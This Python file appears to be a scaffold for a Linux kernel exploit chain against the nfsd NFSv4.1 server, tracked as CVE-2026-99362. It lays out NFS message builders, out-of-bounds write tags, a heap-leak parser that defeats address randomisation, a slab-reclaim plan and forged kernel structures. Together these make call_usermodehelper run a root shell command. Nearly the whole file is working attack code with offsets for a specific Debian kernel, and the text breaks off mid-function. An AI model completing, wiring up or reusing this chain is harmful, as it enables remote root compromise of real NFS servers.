#!/usr/bin/env python3
"""chain2.py -- runnable offline scaffold for the FINAL CVE-2026-99362 chain.

Companion of SPEC2.md.  Nothing here touches a socket: every step is a pure
function over bytes, a plan, or a simulation.  The real wiring is listed in
WIRING_TODO at the bottom and marked TODO(...) inline.

Chain (all offsets justified in SPEC2.md, table "Constants"):

  Phase 0  carrier   EXCHANGE_ID + CREATE_SESSION(maxreqs=42, cached=100)
                     on C0, RECLAIM_COMPLETE, wait out grace, keep C0 open.
  Phase 1  victim    V = CREATE_SESSION(maxreqs=42, cached=100) on C0.
                     dummy-prime 42 slots with cachethis=0 (no OOB copy),
                     discover Succ() with 21-byte marks,
                     repair the marked slots (disarm + re-prime, cachethis=0),
                     arm one writer with the 64-byte leak tag,
                     replay its successor -> 4096-byte live window.
  Phase 2  page      vote win_base from (slot.gi, group_info.gid-pattern)
                     pairs, pick a kmalloc-64 page in the window, prefer one
                     we built: free one group_info, CREATE_SESSION on a fresh
                     socket X -> conn A on that chunk, neighbours = group_infos.
  Phase 3  reclaim   one compound [SEQUENCE(C0) DESTROY(vehicle) OPEN x3]
                     frees T=A+0x80, S=A+0x40, A (descending address) and
                     kmemdup()s layout_A/S/T in ascending address order;
                     re-read the window, repair position by position.
  Phase 4  trigger   close X's fd -> call_xpt_users -> call_usermodehelper.

Usage
-----
  python3 chain2.py --selftest
  python3 chain2.py --todo
  python3 chain2.py --dry-run leak.bin --base 0xffff8881000e27 [--slide 0x3b000000]
"""

import argparse
import struct
import sys

# ---------------------------------------------------------------------------
# Constants.  Every value has a row in SPEC2.md ("Constants" table).
# ---------------------------------------------------------------------------

# struct nfsd4_conn (kmalloc-64, sizeof 0x40)
CN_PERS      = 0x00          # struct list_head cn_persession
CN_PERS_PREV = 0x08
CN_XPRT      = 0x10          # struct svc_xprt *cn_xprt
CN_NX        = 0x18          # cn_xpt_user.u_list.next
CN_PR        = 0x20          # cn_xpt_user.u_list.prev
CN_CB        = 0x28          # cn_xpt_user.callback  (nfsd4_conn_lost)
CN_SES       = 0x30          # struct nfsd4_session *cn_session
CN_FLAGS     = 0x38          # u32 cn_flags
CN_SIZE      = 0x40

SVCPT_USER_SIZE = 0x18       # sizeof(struct svc_xpt_user)
XPT_USERS_OFF   = 0x1e0      # &xprt->xpt_users (measured; header says 0x1d8)
SE_CONNS_OFF    = 0x98       # &session->se_conns
SE_CLIENT_OFF   = 0x30

# struct subprocess_info (include/linux/umh.h)
SI_WORK, SI_COMPLETE = 0x00, 0x20
SI_PATH, SI_ARGV, SI_ENVP = 0x28, 0x30, 0x38
SI_WAIT, SI_RETVAL = 0x40, 0x44
SI_INIT, SI_CLEANUP, SI_DATA = 0x48, 0x50, 0x58
SI_SIZE = 0x60

# struct svc_cred
CR_UID, CR_GID, CR_GROUP_INFO = 0x00, 0x04, 0x08
CR_FLAVOR, CR_RAW_PRINCIPAL = 0x10, 0x18
CR_PRINCIPAL, CR_TARG_PRINC, CR_GSS_MECH = 0x20, 0x28, 0x30
SVC_CRED_SIZE = 0x38

# struct nfsd4_slot (72 bytes in a kmalloc-96 cache -> stride 0x60)
SL_SEQID, SL_STATUS, SL_CRED = 0x00, 0x04, 0x08
SL_DATALEN, SL_OPCNT, SL_FLAGS, SL_DATA = 0x40, 0x44, 0x46, 0x47
SLOT_SIZE = 72
SLOT_STRIDE = 0x60
SLOTS_PER_PAGE = 42          # 4096 / 96, order-0 slab
SL_FREEPTR = 0x30            # SLUB freepointer of kmalloc-96 (measured)

NFSD4_SLOT_INUSE = 0x01
NFSD4_SLOT_CACHETHIS = 0x02
NFSD4_SLOT_INITIALIZED = 0x04
NFSD4_SLOT_CACHED = 0x08
FLAG_ARMED = NFSD4_SLOT_CACHETHIS | NFSD4_SLOT_INITIALIZED | NFSD4_SLOT_CACHED  # 0x0e

# kmalloc-64
C64_SIZE = 0x40
C64_PER_PAGE = 64
C64_FREEPTR = 0x20           # SLUB freepointer of kmalloc-64 (measured)

# tag byte i of the 64-byte payload lands at destination + 7 + i
OOB_BIAS = 7
TAG_CRED = SL_CRED - OOB_BIAS        # 1
TAG_DATALEN = SL_DATALEN - OOB_BIAS  # 57
TAG_OPCNT = SL_OPCNT - OOB_BIAS      # 61
TAG_FLAGS = SL_FLAGS - OOB_BIAS      # 63
TAGLEN = 64

# 21-byte discovery mark.  Measured copy length 68 bytes: it reaches
# Succ+0x2b, i.e. it never touches the Succ freepointer at +0x30.
MARK_L = 21
MARK_COPY_LEN = 68
MARKSEQ = 0x00532700                  # sl_seqid a mark writes into Succ
MARK_UID = 0xFFFFFFFE                 # short-circuits uid_eq(), no deref
MARK_GID = 0xFFFFFFFE
ARM_DATALEN = 4096                    # sl_datalen forged by the arm tag
ARM_COPY_LEN = 100                    # capped by maxresp_cached=100;
                                      # ends at Succ+0x4b (next chunk: +0x60)

GROUP_INFO = 0xFFFFFE0000000008       # cpu_entry_area; ngroups@+0xc == 0
AUTH_NULL_UID = 0xFFFFFFFF            # svcauth_null cred
AUTH_NULL_GID = 0xFFFFFFFF
INIT_GI = 0xFFFF888000000000          # placeholder: groups_alloc(0), kmalloc-8

UID0, NGIDS, GID0 = 5000, 14, 100      # victim uid/gid bait layout
UID_VEH = 2000                         # vehicle uid base (0 gids -> kmalloc-8)

# kernel image, 5.10.0-46-cloud-amd64 (Debian 5.10.262-1)
KTEXT = 0xFFFF_FFFF_8100_0000
CUMH_OFF = 0x9_CDC0                   # call_usermodehelper_exec_work
SH_OFF = 0x107_53D1                   # "/bin/sh" in rodata
MODLO, MODHI = 0xFFFF_FFFF_C000_0000, 0xFFFF_FFFF_D000_0000
HLO, HHI = 0xFFFF_8000_0000_0000, 0xFFFF_C900_0000_0000
POISON1, POISON2 = 0xDEAD000000000100, 0xDEAD000000000122
KSTEP, KBASE_RANGE = 0x200000, 0x40000000
ANCHORS = (0x1262C0, 0x17D0E40, 0x17D8CC0, 0x1802B20, 0x350C0, 0x35180,
           0x39740, 0xE3A000, 0xE445C0, 0xE44EE0, 0xE45700, 0xE457C0,
           0xE458E0, 0xE46580, 0xE46FC0, 0xE48FA0, 0x16521E0, 0x16526E8)

# NFSv4 status codes
E_OK = 0
E_JUKEBOX = 10008
E_BADSESSION = 10052
E_DELAY = 10056
E_MISORDERED = 10063                  # clean slot, probe refused
E_CONN_NOT_BOUND = 10067              # mark reply, also marks' sl_status
E_FALSE_RETRY = 10076                 # marked slot, probe hit
E_REP_TOO_BIG_TO_CACHE = 10073

# NFSv4.1 opcodes
OP_SEQUENCE, OP_DESTROY_SESSION = 53, 44
OP_OPEN, OP_PUTFH, OP_LOOKUP, OP_GETFH, OP_PUTROOTFH = 18, 22, 15, 10, 24
OP_EXCHANGE_ID, OP_CREATE_SESSION = 42, 43
OP_RECLAIM_COMPLETE = 58
AUTH_NULL, AUTH_UNIX = 0, 1
PROOF = b"r"
CMD = b"id>/srv/nfs/shared/r"         # 20 bytes, layout_T limit is 20


# ---------------------------------------------------------------------------
# byte helpers
# ---------------------------------------------------------------------------
def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x & 0xFFFFFFFFFFFFFFFF)


def pad4(n):
    return (4 - n % 4) % 4


def opaque(b):
    return p32(len(b)) + b + b"\x00" * pad4(len(b))


def q64(b, o):
    if o < 0 or o + 8 > len(b):
        return None
    return struct.unpack_from("<Q", b, o)[0]


def d32(b, o):
    if o < 0 or o + 4 > len(b):
        return None
    return struct.unpack_from("<I", b, o)[0]


def put64(b, o, v):
    struct.pack_into("<Q", b, o, v & 0xFFFFFFFFFFFFFFFF)


def put32(b, o, v):
    struct.pack_into("<I", b, o, v & 0xFFFFFFFF)


def canon(p):
    return p is not None and HLO <= p < HHI


def in_mod(p):
    return p is not None and MODLO <= p < MODHI


def a64(p):
    return "None" if p is None else "%#x" % p


# ---------------------------------------------------------------------------
# wire builders (pure; the real client only appends rpc()/send/recv)
# ---------------------------------------------------------------------------
def rpc(xid, body, flavor=AUTH_NULL, cred=None):
    if flavor == AUTH_NULL:
        c = p32(AUTH_NULL) + p32(0)
    else:
        uid, gids, name = cred if cred else (0, [], b"chain2")
        cb = (p32(0) + opaque(name) + p32(uid) + p32(0) + p32(len(gids))
              + b"".join(p32(g) for g in gids))
        c = p32(AUTH_UNIX) + p32(len(cb)) + cb
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1)
            + c + p32(0) + p32(0) + body)


def compound(tag, ops):
    """tag is bytes.  Ops are raw encodings."""
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def op_sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def op_destroy_session(sid):
    return p32(OP_DESTROY_SESSION) + sid


def op_open(clid, owner):
    """OPEN(CLAIM_FH|NOCREATE): owner is the 64-byte kmalloc-64 payload.
    A PUTFH of the export filehandle must precede it (TODO(client))."""
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid)
            + opaque(owner) + p32(0) + p32(4))


def op_reclaim_complete():
    return p32(OP_RECLAIM_COMPLETE) + p32(0)


def op_exchange_id(clid_owner, verifier):
    return (p32(OP_EXCHANGE_ID) + p64(verifier) + opaque(clid_owner)
            + p32(0) + p32(0) + p32(0))


def chan(cached, slots, maxops=16):
    """channel_attrs4: hdrpad, maxreqsz, maxrespsz, maxresp_cached, maxops,
    maxreqs, rdma_ird.  slots -> ca_maxrequests -> number of slots."""
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(maxops) + p32(slots) + p32(0))


def op_create_session(clid, seq, cached, slots, maxops=16):
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan(cached, slots, maxops) + chan(0, 1) + p32(0) + p32(1) + p32(0))


# ---------------------------------------------------------------------------
# tag builders
# ---------------------------------------------------------------------------
def build_mark(taglen=MARK_L):
    """Discovery mark: SEQ(w, sl_seqid+1, cachethis=1, tag=21B).

    Copy length is MARK_COPY_LEN (measured); it reaches Succ+0x2b, so a free
    chunk keeps its freepointer (0x30).  uid/gid 0xFFFFFFFE short-circuit
    same_creds() -> the reply is a pure error status (10067 measured)."""
    if not 21 <= taglen <= 28:
        raise ValueError("mark length outside the measured 21..28 window")
    t = bytearray(taglen)
    put32(t, 1, MARK_UID)
    put32(t, 5, MARK_GID)
    put64(t, 9, GROUP_INFO)
    return bytes(t)


def mark_probe_seqid(taglen=MARK_L):
    """seqid a probe must use to see 10076 on a marked slot.

    L <= 25: the 4 bytes that land on Succ+0 come from the cached reply prefix
    (measured 0x00532700).  L >= 26: they come from tag[25..28] (zeros) -> 0."""
    return MARKSEQ if taglen <= 25 else 0


def build_arm(datalen=ARM_DATALEN):
    """64-byte leak tag.  Leaves cr_principal/raw/targ/gss at 0 and forges
    sl_datalen=datalen, sl_opcnt=1, flags=0x0e."""
    t = bytearray(TAGLEN)
    put32(t, TAG_CRED + CR_UID, AUTH_NULL_UID)
    put32(t, TAG_CRED + CR_GID, AUTH_NULL_GID)
    put64(t, TAG_CRED + CR_GROUP_INFO, GROUP_INFO)
    put32(t, TAG_DATALEN, datalen)
    struct.pack_into("<H", t, TAG_OPCNT, 1)
    t[TAG_FLAGS] = FLAG_ARMED
    return bytes(t)


def build_short_tag():
    """42-byte tag of nfs2root_final.py:170: same cred head, forces the reply
    to 10067, which is what makes the arm's sl_seqid become MARKSEQ."""
    t = bytearray(42)
    t[0] = 0xFA
    put32(t, 1, AUTH_NULL_UID)
    put32(t, 5, AUTH_NULL_GID)
    put64(t, 9, GROUP_INFO)
    return bytes(t)


def build_disarm(uid=MARK_UID):
    """64-byte cred that is free-safe and replay-proof: gi=0 (kfree(NULL)),
    uid 0xFFFFFFFE so no AUTH_NULL/AUTH_UNIX request can match it."""
    t = bytearray(TAGLEN)
    put32(t, TAG_CRED + CR_UID, uid)
    put32(t, TAG_CRED + CR_GID, uid)
    put64(t, TAG_CRED + CR_GROUP_INFO, 0)
    put32(t, TAG_DATALEN, 0)
    struct.pack_into("<H", t, TAG_OPCNT, 1)
    t[TAG_FLAGS] = FLAG_ARMED
    return bytes(t)


def build_forge(principal, uid=0x12345678):
    """Free-path tag: cr_principal is the address kfree() will receive,
    cr_group_info MUST stay 0 (put_group_info would write to the RO page)."""
    if not canon(principal):
        raise ValueError("principal %r is not a canonical kernel pointer"
                         % (principal,))
    t = bytearray(TAGLEN)
    put32(t, TAG_CRED + CR_UID, uid)
    put64(t, TAG_CRED + CR_GROUP_INFO, 0)
    put64(t, TAG_CRED + CR_PRINCIPAL, principal)
    put32(t, TAG_DATALEN, 0)
    struct.pack_into("<H", t, TAG_OPCNT, 1)
    t[TAG_FLAGS] = FLAG_ARMED
    return bytes(t)


def arm_seqid(arm_reply_status, datalen=ARM_DATALEN):
    """sl_seqid the armed successor carries afterwards.

    Measured rule: the cached reply prefix writes it; a 10067 reply leaves
    0x00532700, a clean reply leaves 0.  Replay with the wrong value is a
    no-op (nfs4state.c:3757-3775 returns before any store), so the caller may
    try both."""
    return MARKSEQ if arm_reply_status == E_CONN_NOT_BOUND else 0


def replay_seqids(arm_reply_status=None, known=None):
    if known is not None:
        return [known]
    if arm_reply_status is None:
        return [MARKSEQ, 0]
    return [arm_seqid(arm_reply_status), 0 if arm_reply_status == E_CONN_NOT_BOUND else MARKSEQ]


# ---------------------------------------------------------------------------
# blob parsing
# ---------------------------------------------------------------------------
def is_conn(blob, o):
    """A live nfsd4_conn at blob offset o (o may be negative: Succ starts
    before the window)."""
    if o + CN_SIZE > len(blob) or o < -CN_SIZE:
        return None
    cb = q64(blob, o + CN_CB) if o >= 0 else None
    xp = q64(blob, o + CN_XPRT) if o >= 0 else None
    ses = q64(blob, o + CN_SES) if o >= 0 else None
    if not in_mod(cb) or not canon(xp) or not canon(ses):
        return None
    if d32(blob, o + CN_FLAGS) is None or d32(blob, o + CN_FLAGS) > 3:
        return None
    d = dict(o=o, cb=cb, xp=xp, ses=ses, flags=d32(blob, o + CN_FLAGS),
             pers=q64(blob, o + CN_PERS), persp=q64(blob, o + CN_PERS_PREV),
             nx=q64(blob, o + CN_NX), pr=q64(blob, o + CN_PR))
    d["singleton"] = (d["nx"] == d["pr"])
    d["se_conns"] = d["ses"] + SE_CONNS_OFF
    d["pers_ok"] = (d["pers"] == d["se_conns"] and d["persp"] == d["se_conns"])
    d["xpt_off"] = (d["nx"] - d["xp"]) if d["singleton"] else None
    return d


def parse_candidates(blob, base=None, step=1):
    """All conn-shaped records in a leak window, with absolute addresses when
    the window base is known."""
    out = []
    for o in range(-CN_SIZE + 8, len(blob) - CN_SIZE + 1, step):
        c = is_conn(blob, o)
        if c:
            c["addr"] = None if base is None else base + o
            c["page_off"] = None if base is None else (base + o) & 0xFFF
            out.append(c)
    return out


def gi_index(chunk, ngroups=NGIDS, gid0=GID0):
    """If `chunk` is a 14-gid group_info built by our priming, return the
    slot index it belongs to (usage must be 1, gids are 8+4k)."""
    if len(chunk) < 8 + 4 * ngroups:
        return None
    usage, n = struct.unpack_from("<iI", chunk, 0)
    if usage != 1 or n != ngroups:
        return None
    for i in range(64):
        ok = True
        for k in range(ngroups):
            if struct.unpack_from("<I", chunk, 8 + 4 * k)[0] != gid0 + ngroups * i + k:
                ok = False
                break
        if ok:
            return i
    return None


def parse_slots(blob, uid0=UID0, nslots=SLOTS_PER_PAGE):
    """Slot records visible in the window.  A slot is recognised by its cred
    (uid 5000+i, gid 0, flavor AUTH_UNIX or AUTH_NULL, canonical group_info)."""
    out = []
    for o in range(-SL_DATA + 8, len(blob) - SL_CRED - SVC_CRED_SIZE):
        uid = d32(blob, o + SL_CRED + CR_UID)
        if uid is None or not (uid0 <= uid < uid0 + nslots):
            continue
        gid = d32(blob, o + SL_CRED + CR_GID)
        flavor = d32(blob, o + SL_CRED + CR_FLAVOR)
        gi = q64(blob, o + SL_CRED + CR_GROUP_INFO)
        if gid != 0 or flavor not in (AUTH_NULL, AUTH_UNIX):
            continue
        if not (canon(gi) or gi == GROUP_INFO):
            continue
        out.append(dict(o=o, idx=uid - uid0, gi=gi,
                        seqid=d32(blob, o + SL_SEQID),
                        flags=blob[o + SL_FLAGS] if o + SL_FLAGS < len(blob) else None))
    return out


def vote_window_base(blob, slots=None):
    """Recover the absolute address of blob[0].

    Anchor: a visible slot's cr_group_info is an absolute pointer to its
    14-gid group_info; the same chunk is visible in the target page and its
    gids encode the slot index.  base = slot.gi - blob_offset(group_info).
    Requires >= 2 agreeing votes (or 1 vote + a consistent 0x60 grid)."""
    slots = slots if slots is not None else parse_slots(blob)
    votes = {}
    detail = []
    for s in slots:
        if not canon(s["gi"]):
            continue
        for o in range(0, len(blob) - C64_SIZE + 1):
            idx = gi_index(blob[o:o + C64_SIZE])
            if idx is None or idx != s["idx"]:
                continue
            base = s["gi"] - o
            # structural check: the slot record must sit on the 0x60 grid of
            # a 4 KiB slab page
            if ((base + s["o"]) & 0xFFF) % SLOT_STRIDE:
                continue
            votes[base] = votes.get(base, 0) + 1
            detail.append((s["idx"], s["gi"], o, base))
    if not votes:
        return None, []
    base, n = max(votes.items(), key=lambda kv: kv[1])
    return (base if n >= 1 else None), detail


def page_boundary(blob, base):
    """Blob offset of the first byte of the next physical page."""
    return 0x1000 - (base & 0xFFF)


def analyse_window(blob, base=None):
    """Everything the exploit needs to know about one leak window."""
    base = base if base is not None else None
    slots = parse_slots(blob)
    if base is None:
        base, votes = vote_window_base(blob, slots)
    else:
        votes = []
    conns = parse_candidates(blob, base)
    b = page_boundary(blob, base) if base is not None else None
    for c in conns:
        c["in_next_page"] = (b is not None and c["o"] >= b)
    return dict(base=base, votes=votes, slots=slots, conns=conns,
                boundary=b, blob=blob)


# ---------------------------------------------------------------------------
# target selection (phase 2)
# ---------------------------------------------------------------------------
def find_target(blob, base, slots=None):
    """Pick A such that:
         * A is a live conn, singleton xpt_users (nx == pr == xp+0x1e0)
         * cn_persession is the singleton se_conns head
         * A+0x40 and A+0x80 are fully visible and are OUR group_infos
         * A+0xC0 fits in the window (all three chunks readable)
       Score prefers (1) a page with a single conn (the page we built), then
       (2) neighbours no visible slot points at (freeing them cannot dangle).
       Returns (cand, reasons)."""
    conns = parse_candidates(blob, base)
    slots = parse_slots(blob) if slots is None else slots
    live_gi = set(x["gi"] for x in slots)
    reasons = []
    best, best_score = None, None
    for c in conns:
        o = c["o"]
        if o < 0:
            reasons.append("conn at %s starts before the window" % a64(c["addr"]))
            continue
        if o + 3 * C64_SIZE > len(blob):
            reasons.append("conn@%s: A+0x80 truncated" % a64(c["addr"]))
            continue
        if not c["singleton"]:
            reasons.append("conn@%s: xpt_users not singleton" % a64(c["addr"]))
            continue
        if c["xpt_off"] not in (0x1D8, XPT_USERS_OFF):
            reasons.append("conn@%s: nx-xp=%s not xpt_users"
                           % (a64(c["addr"]), a64(c["xpt_off"])))
            continue
        if not c["pers_ok"]:
            reasons.append("conn@%s: cn_persession not se_conns" % a64(c["addr"]))
            continue
        nb, ok = [], True
        for k in (1, 2):
            off = o + k * C64_SIZE
            idx = gi_index(blob[off:off + C64_SIZE])
            nbc = is_conn(blob, off)
            naddr = c["addr"] + k * C64_SIZE
            nb.append(dict(addr=naddr, gi_index=idx, conn=(nbc is not None),
                           referenced=(naddr in live_gi)))
            if nbc is not None:
                reasons.append("conn@%s: A+%#x is a conn" % (a64(c["addr"]), k * 0x40))
                ok = False
            if idx is None:
                reasons.append("conn@%s: A+%#x not our group_info (14-gid bait)"
                               % (a64(c["addr"]), k * 0x40))
                ok = False
        if not ok:
            continue
        if o + 3 * C64_SIZE + SL_DATA > len(blob):
            reasons.append("conn@%s: window too short for T" % a64(c["addr"]))
            continue
        page = c["addr"] & ~0xFFF
        n_page = len([x for x in conns if (x["addr"] & ~0xFFF) == page])
        cand = dict(A=c["addr"], S=c["addr"] + C64_SIZE,
                    T=c["addr"] + 2 * C64_SIZE, conn=c, neighbours=nb, blob_o=o,
                    built_like=(n_page == 1),
                    orphan_neighbours=not any(n["referenced"] for n in nb))
        score = (0 if cand["built_like"] else 1,
                 0 if cand["orphan_neighbours"] else 1, -o)
        if best_score is None or score < best_score:
            best, best_score = cand, score
    return best, reasons


def plan_build_page(page_off, run, base):
    """Choose the free/reclaim recipe for a self-built page.

    `run` = ascending list of 3+ consecutive live group_info addresses.
    A must be the LOWEST of the three so that A+0x40 (S) and A+0x80 (T) are
    the two following chunks, which stay live group_infos."""
    addrs = [a for a in run if a + 2 * C64_SIZE in run and a + C64_SIZE in run]
    if not addrs:
        return None
    g0 = addrs[0]
    return dict(free=g0, A=g0, S=g0 + C64_SIZE, T=g0 + 2 * C64_SIZE,
                keep=[g0 + C64_SIZE, g0 + 2 * C64_SIZE],
                note="free the lowest chunk of a 3-run, CREATE_SESSION on X")


# ---------------------------------------------------------------------------
# layouts (phase 3)
# ---------------------------------------------------------------------------
def build_layout_A(links, xp, ses=None, cumh=CUMH_OFF, stamp=0, slide=None):
    """conn chunk A == subprocess_info base (u = A+0x18).

    0x00 cn_persession.next   real, from the leak (== ses+0x98)
    0x08 cn_persession.prev   real
    0x10 cn_xprt              real
    0x18 u.list.next          real (== xp+0x1e0 for a singleton)
    0x20 u.list.prev          real  -- the SLUB freepointer slot of a freed
                                      chunk, hence A must be reclaimed before
                                      the trigger (DEBUG_LIST)
    0x28 u.callback           call_usermodehelper_exec_work
    0x30 cn_session           real (only read by nfsd4_del_conns); when it is
                              unknown we keep 0 and store `stamp` at 0x34
    0x38 cn_flags = 0         == sub_info->complete (must be NULL)
    """
    if slide is not None:
        cumh = KTEXT + slide + CUMH_OFF
    b = bytearray(CN_SIZE)
    put64(b, CN_PERS, links["pers"])
    put64(b, CN_PERS_PREV, links["persp"])
    put64(b, CN_XPRT, xp)
    put64(b, CN_NX, links["nx"])
    put64(b, CN_PR, links["pr"])
    put64(b, CN_CB, cumh)
    put64(b, CN_SES, ses or 0)
    if ses is None:
        put32(b, 0x34, stamp)
    put64(b, CN_FLAGS, 0)
    return bytes(b)


def build_layout_S(t, sh, stamp=0, slide=None):
    """chunk S = A+0x40 = sub_info+0x28.

    0x00 path    = "/bin/sh"
    0x08 argv    = T
    0x10 envp    = T+0x18 ({NULL})
    0x18 wait    = 0   (UMH_NO_WAIT: kernel_thread, no complete/init/cleanup,
                        therefore no kfree of the forged chunk)
    0x20 init    = NULL (async calls commit_creds directly)
    0x28 cleanup = NULL
    0x30 data    = NULL
    0x38 stamp   (unused: past sizeof(struct subprocess_info))
    """
    if slide is not None:
        sh = KTEXT + slide + SH_OFF
    b = bytearray(CN_SIZE)
    put64(b, SI_PATH - SI_PATH, sh)
    put64(b, SI_ARGV - SI_PATH, t)
    put64(b, SI_ENVP - SI_PATH, t + 0x18)
    put64(b, 0x38, stamp & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def build_layout_T(t, sh, cmd=CMD, stamp=0, slide=None):
    """chunk T = A+0x80 = argv[] + strings.
    0x00 argv[0] = "/bin/sh", 0x08 argv[1] = T+0x20, 0x10 argv[2] = T+0x23,
    0x18 argv[3] = NULL == envp[0], 0x20 "-c\\0", 0x23 command."""
    if slide is not None:
        sh = KTEXT + slide + SH_OFF
    if b"\x00" in cmd:
        raise ValueError("command contains NUL")
    if 0x23 + len(cmd) + 1 > 0x38:
        raise ValueError("command too long: %d (max 20)" % len(cmd))
    b = bytearray(CN_SIZE)
    put64(b, 0x00, sh)
    put64(b, 0x08, t + 0x20)
    put64(b, 0x10, t + 0x23)
    b[0x20:0x23] = b"-c\x00"
    b[0x23:0x23 + len(cmd)] = cmd
    put64(b, 0x38, stamp & 0xFFFFFFFFFFFFFFFF)
    return bytes(b)


def build_layouts(a, s, t, links, xp, ses, sh, cmd=CMD, stamps=(0, 0, 0)):
    return {"A": build_layout_A(links, xp, ses, sh=sh),
            "S": build_layout_S(t, sh, stamps[1]),
            "T": build_layout_T(t, sh, cmd, stamps[2])}


def classify_chunk(data):
    """Identify what currently occupies a 64-byte target position."""
    if data is None or len(data) < CN_SIZE:
        return "unreadable"
    if is_conn(data, 0):
        return "conn"
    if gi_index(data) is not None:
        return "group_info"
    if data[0x20:0x23] == b"-c\x00":
        return "layout_T"
    if q64(data, 0x00) is not None and q64(data, 0x00) >= KTEXT \
            and q64(data, 0x08) is not None and canon(q64(data, 0x08)) \
            and d32(data, 0x18) == 0:
        return "layout_S"
    if KTEXT <= (q64(data, CN_CB) or 0) < KTEXT + KBASE_RANGE \
            and q64(data, CN_FLAGS) == 0 and canon(q64(data, 0x00)):
        return "layout_A"
    return "unknown"


STAMP_AREA = {"A": (0x34, 4), "S": (0x38, 8), "T": (0x38, 8)}


def chunk_matches(data, layout, name=None):
    """Content equality with the per-OPEN stamp area masked.

    layout_A keeps cn_flags@0x38 exact (must stay 0); its stamp lives at 0x34
    (unused upper half of cn_session).  layout_S/T stamp the 8 bytes at 0x38,
    which are past sizeof(struct subprocess_info) and past the command NUL."""
    if data is None or len(data) < len(layout):
        return False
    b, e = bytearray(data[:len(layout)]), bytearray(layout)
    if name in STAMP_AREA:
        o, n = STAMP_AREA[name]
        b[o:o + n] = e[o:o + n] = bytes(n)
    return bytes(b) == bytes(e)


# ---------------------------------------------------------------------------
# phase 3 planning
# ---------------------------------------------------------------------------
TARGET_NAMES = ("T", "S", "A")      # required free order: descending address


def plan_frees(targets, order=TARGET_NAMES):
    """Assign the three targets to destination slot indices of the vehicle.

    free_session_slots() walks se_slots[] with an ASCENDING index and the SLUB
    freelist of the freed chunks is LIFO with the per-CPU freelist, so the
    target with the LOWEST address must have the HIGHEST index: it is then
    freed last and comes back first (inst2-reclaim.log:44,330)."""
    addrs = [targets[n] for n in order]
    if len(set(addrs)) != 3:
        raise ValueError("duplicate targets")
    if not (addrs[0] > addrs[1] > addrs[2]):
        raise ValueError("free order must be descending address: %s"
                         % [a64(a) for a in addrs])
    nslots = targets.get("nslots", SLOTS_PER_PAGE)
    lo = nslots - 3
    out = []
    for k, name in enumerate(order):
        out.append(dict(name=name, addr=addrs[k], dst_idx=lo + k,
                        src_idx=lo + k - 1))
    return out


def plan_spray(frees):
    """Allocation order = reverse of the free order (LIFO)."""
    return [dict(name=f["name"], addr=f["addr"], owner_layout=f["name"])
            for f in reversed(frees)]


def plan_compound(carrier_sid, carrier_seqid, vehicle_sid, frees, owners):
    """ONE compound: SEQUENCE(carrier, cachethis=0) + DESTROY(vehicle)
    + one OPEN per owner name.  Same thread/CPU -> LIFO is exact."""
    ops = [op_sequence(carrier_sid, carrier_seqid, 0, 0),
           op_destroy_session(vehicle_sid)]
    for name, owner in owners:
        ops.append(op_open(0, owner))       # clid patched by the client
    return compound(b"", ops)


def repair_plan(targets, window, want, max_repairs=6):
    """Compare the re-read window with the intended layouts.

    Returns a list of actions:
      {"kfree": addr, "open": name}   for a chunk that holds a spray chunk
      {"abort": reason}               when the kfree would be a double free.
    """
    acts = []
    for name in ("A", "S", "T"):
        addr = targets[name]
        data = window.get(addr)
        kind = classify_chunk(data)
        if chunk_matches(data, want[name], name):
            continue
        if kind in ("conn", "group_info"):
            acts.append(dict(abort="%s@%s still %s: the forge kfree missed; "
                                   "re-plan, never kfree it again"
                             % (name, a64(addr), kind)))
            continue
        if len([a for a in acts if "kfree" in a]) >= max_repairs:
            acts.append(dict(abort="repair budget exhausted"))
            break
        acts.append(dict(kfree=addr, open=name, why=kind))
    return acts


# ---------------------------------------------------------------------------
# assertions
# ---------------------------------------------------------------------------
class Refuse(Exception):
    """A pre-condition of an irreversible action is not met."""


def _need(cond, fmt, *a):
    if not cond:
        raise Refuse(fmt % a if a else fmt)
    return True


def assert_singleton(c):
    _need(c["nx"] == c["pr"], "xpt_users not singleton: nx=%s pr=%s",
          a64(c["nx"]), a64(c["pr"]))
    off = c["nx"] - c["xp"]
    _need(off in (0x1D8, XPT_USERS_OFF), "nx-xp=%#x is not &xpt_users", off)
    return True


def assert_persession(c):
    _need(c["pers_ok"], "cn_persession %s/%s != se_conns %s",
          a64(c["pers"]), a64(c["persp"]), a64(c["se_conns"]))
    return True


def assert_conn(c):
    _need(c["cb"] is not None and in_mod(c["cb"]), "callback %s not nfsd.ko",
          a64(c["cb"]))
    _need(canon(c["xp"]) and canon(c["ses"]), "xp/ses not heap")
    _need(c["flags"] <= 3, "cn_flags=%d", c["flags"])
    return True


def assert_not_conn(blob, off):
    _need(is_conn(blob, off) is None, "chunk at +%#x is a live conn", off)
    return True


def assert_ours_group_info(chunk, expect_index=None):
    idx = gi_index(chunk)
    _need(idx is not None, "chunk is not a 14-gid group_info of ours")
    if expect_index is not None:
        _need(idx == expect_index, "group_info index %d != %d", idx, expect_index)
    return True


def assert_page_identity(now, before, anchors=()):
    _need(now["base"] is not None, "window base lost (vote failed)")
    _need(now["base"] == before["base"], "window moved: %s -> %s",
          a64(before["base"]), a64(now["base"]))
    for o, want in anchors:
        _need(now["blob"][o:o + len(want)] == want, "anchor at blob+%#x changed", o)
    return True


def assert_trigger_ready(a_chunk, s_chunk, t_chunk, a_addr, s_addr, t_addr, xp,
                         slide, cmd=CMD):
    """Pre-flight of phase 4.  Raises Refuse (never trigger) otherwise."""
    # DEBUG_LIST: __list_del_entry_valid() dereferences prev and next
    nx, pr = q64(a_chunk, CN_NX), q64(a_chunk, CN_PR)
    head = xp + XPT_USERS_OFF
    _need(nx == head and pr == head,
          "u.list links are %s/%s, not the singleton head %s (a freed A keeps "
          "the SLUB freepointer at +0x20 -> DEBUG_LIST BUG)",
          a64(nx), a64(pr), a64(head))
    _need(q64(a_chunk, CN_CB) == KTEXT + slide + CUMH_OFF,
          "callback %s != call_usermodehelper_exec_work",
          a64(q64(a_chunk, CN_CB)))
